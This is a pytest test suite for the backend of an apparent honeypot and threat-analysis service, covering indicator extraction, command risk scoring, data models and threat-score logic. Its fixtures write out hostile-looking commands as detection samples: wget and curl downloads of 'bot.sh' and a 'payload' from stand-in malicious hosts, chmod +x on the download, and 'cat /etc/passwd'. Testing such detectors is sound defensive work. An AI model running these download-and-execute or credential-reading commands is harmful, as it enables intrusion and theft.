"""
Test Suite for Backend API

Run with: pytest tests/ -v
"""

import pytest
import asyncio
from datetime import datetime
from unittest.mock import AsyncMock, patch, MagicMock

# Test utilities
import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'backend'))


class TestUtils:
    """Test utility functions."""
    
    def test_is_valid_ip_v4(self):
        from utils import is_valid_ip
        assert is_valid_ip("192.168.1.1") == True
        assert is_valid_ip("10.0.0.1") == True
        assert is_valid_ip("255.255.255.255") == True
        assert is_valid_ip("0.0.0.0") == True
    
    def test_is_valid_ip_invalid(self):
        from utils import is_valid_ip
        assert is_valid_ip("256.1.1.1") == False
        assert is_valid_ip("192.168.1") == False
        assert is_valid_ip("not.an.ip") == False
        assert is_valid_ip("") == False
    
    def test_is_private_ip(self):
        from utils import is_private_ip
        assert is_private_ip("192.168.1.1") == True
        assert is_private_ip("10.0.0.1") == True
        assert is_private_ip("172.16.0.1") == True
        assert is_private_ip("127.0.0.1") == True
        assert is_private_ip("8.8.8.8") == False
        assert is_private_ip("1.1.1.1") == False
    
    def test_extract_urls(self):
        from utils import extract_urls
        text = "wget http://malware.com/bot.sh && curl https://evil.net/payload"
        urls = extract_urls(text)
        assert "http://malware.com/bot.sh" in urls
        assert "https://evil.net/payload" in urls
    
    def test_extract_domains(self):
        from utils import extract_domains
        text = "connecting to c2-server.malicious.net and backup.evil.com"
        domains = extract_domains(text)
        assert "c2-server.malicious.net" in domains
        assert "backup.evil.com" in domains
    
    def test_extract_ips(self):
        from utils import extract_ips
        text = "attack from 192.168.1.100 targeting 10.0.0.5"
        ips = extract_ips(text)
        assert "192.168.1.100" in ips
        assert "10.0.0.5" in ips
    
    def test_extract_hashes(self):
        from utils import extract_hashes
        md5 = "d41d8cd98f00b204e9800998ecf8427e"
        sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        text = f"file hash md5:{md5} sha256:{sha256}"
        
        hashes = extract_hashes(text)
        assert md5 in hashes["md5"]
        assert sha256 in hashes["sha256"]
    
    def test_analyze_commands_suspicious(self):
        from utils import analyze_commands
        commands = [
            "wget http://malware.com/bot.sh",
            "chmod +x bot.sh",
            "cat /etc/passwd"
        ]
        result = analyze_commands(commands)
        assert result["risk_level"] in ["medium", "high", "critical"]
        assert result["suspicious_count"] >= 2
    
    def test_analyze_commands_safe(self):
        from utils import analyze_commands
        commands = ["ls -la", "pwd", "echo hello"]
        result = analyze_commands(commands)
        assert result["risk_level"] == "low"
        assert result["suspicious_count"] == 0
    
    def test_analyze_credentials_weak(self):
        from utils import analyze_credentials
        result = analyze_credentials("root", "admin")
        assert result["is_common_user"] == True
        assert result["is_weak_password"] == True
    
    def test_calculate_hashes(self):
        from utils import calculate_md5, calculate_sha256
        data = "test"
        assert calculate_md5(data) == "098f6bcd4621d373cade4e832627b4f6"
        assert len(calculate_sha256(data)) == 64


class TestModels:
    """Test Pydantic models."""
    
    def test_attack_create_model(self):
        from models import AttackCreate
        attack = AttackCreate(
            source_ip="192.168.1.100",
            node_id="honeypot-ssh-1",
            protocol="ssh",
            username="root",
            password="admin123",
            commands=["whoami"]
        )
        assert attack.source_ip == "192.168.1.100"
        assert attack.protocol == "ssh"
    
    def test_ioc_create_model(self):
        from models import IOCCreate
        ioc = IOCCreate(
            type="ip",
            value="192.168.1.100",
            risk_score=7.5
        )
        assert ioc.type == "ip"
        assert ioc.risk_score == 7.5
    
    def test_pattern_create_model(self):
        from models import PatternCreate
        pattern = PatternCreate(
            pattern_type="brute_force",
            description="SSH brute force detected",
            indicators=["192.168.1.100"],
            attack_count=100,
            risk_level="high"
        )
        assert pattern.pattern_type == "brute_force"
        assert pattern.risk_level == "high"


class TestLoadBalancer:
    """Test load balancer functions."""
    
    def test_least_connections_selection(self):
        """Test that node with least connections is selected."""
        # Mock nodes with different connection counts
        nodes = {
            "node1": {"active_connections": 10},
            "node2": {"active_connections": 5},
            "node3": {"active_connections": 15}
        }
        
        # Node2 should be selected (lowest connections)
        min_node = min(nodes.keys(), key=lambda k: nodes[k]["active_connections"])
        assert min_node == "node2"
    
    def test_connection_increment_decrement(self):
        """Test thread-safe connection counting."""
        import threading
        
        connections = {"count": 0}
        lock = threading.Lock()
        
        def increment():
            with lock:
                connections["count"] += 1
        
        def decrement():
            with lock:
                connections["count"] -= 1
        
        # Simulate concurrent connections
        threads = []
        for _ in range(100):
            threads.append(threading.Thread(target=increment))
            threads.append(threading.Thread(target=decrement))
        
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        
        # Should be back to 0
        assert connections["count"] == 0


class TestCollector:
    """Test collector functionality."""
    
    def test_event_parsing(self):
        """Test parsing Redis stream events."""
        import json
        
        event_data = {
            "data": json.dumps({
                "source_ip": "192.168.1.100",
                "protocol": "ssh",
                "username": "root"
            })
        }
        
        parsed = json.loads(event_data["data"])
        assert parsed["source_ip"] == "192.168.1.100"
        assert parsed["protocol"] == "ssh"
    
    def test_geolocation_enrichment(self):
        """Test basic geolocation logic."""
        from utils import is_private_ip
        
        ip = "192.168.1.100"
        if is_private_ip(ip):
            geo = {"country": "Private", "city": "Local"}
        else:
            geo = {"country": "Unknown", "city": "Unknown"}
        
        assert geo["country"] == "Private"


class TestAnalyzer:
    """Test analyzer functionality."""
    
    def test_brute_force_threshold(self):
        """Test brute force detection threshold."""
        THRESHOLD = 10
        
        attempts = [
            {"ip": "192.168.1.100", "count": 5},
            {"ip": "192.168.1.101", "count": 15},
            {"ip": "192.168.1.102", "count": 25}
        ]
        
        brute_force_ips = [a for a in attempts if a["count"] >= THRESHOLD]
        assert len(brute_force_ips) == 2
    
    def test_threat_score_calculation(self):
        """Test threat score algorithm."""
        def calculate_score(attack_count, unique_users, unique_cmds, nodes_hit):
            score = 0
            score += min(3.0, attack_count / 50)
            score += min(2.0, unique_users / 25)
            score += min(2.0, unique_cmds / 20)
            score += min(1.5, nodes_hit / 3)
            return min(10.0, score)
        
        # High activity attacker
        high_score = calculate_score(200, 50, 30, 4)
        assert high_score > 7.0
        
        # Low activity attacker
        low_score = calculate_score(10, 5, 2, 1)
        assert low_score < 3.0
    
    def test_risk_level_classification(self):
        """Test risk level from score."""
        def get_risk_level(score):
            if score >= 8:
                return "critical"
            elif score >= 6:
                return "high"
            elif score >= 4:
                return "medium"
            return "low"
        
        assert get_risk_level(9.5) == "critical"
        assert get_risk_level(7.0) == "high"
        assert get_risk_level(5.0) == "medium"
        assert get_risk_level(2.0) == "low"


# ============================================================================
# Integration Test Fixtures (require running services)
# ============================================================================

@pytest.fixture
def mock_mongodb():
    """Mock MongoDB connection."""
    mock_db = MagicMock()
    mock_db.attacks = MagicMock()
    mock_db.iocs = MagicMock()
    mock_db.patterns = MagicMock()
    mock_db.threat_scores = MagicMock()
    return mock_db


@pytest.fixture
def mock_redis():
    """Mock Redis connection."""
    mock_client = MagicMock()
    mock_client.ping.return_value = True
    mock_client.xadd.return_value = "1234567890-0"
    return mock_client


class TestIntegration:
    """Integration tests (require mocks or running services)."""
    
    @pytest.mark.skip(reason="Requires running MongoDB")
    async def test_db_connection(self):
        from db import get_database
        db = await get_database()
        assert db is not None
    
    @pytest.mark.skip(reason="Requires running services")
    async def test_api_health_check(self):
        import httpx
        async with httpx.AsyncClient() as client:
            response = await client.get("http://localhost:8001/api/health")
            assert response.status_code == 200


# ============================================================================
# Run tests
# ============================================================================

if __name__ == "__main__":
    pytest.main([__file__, "-v"])
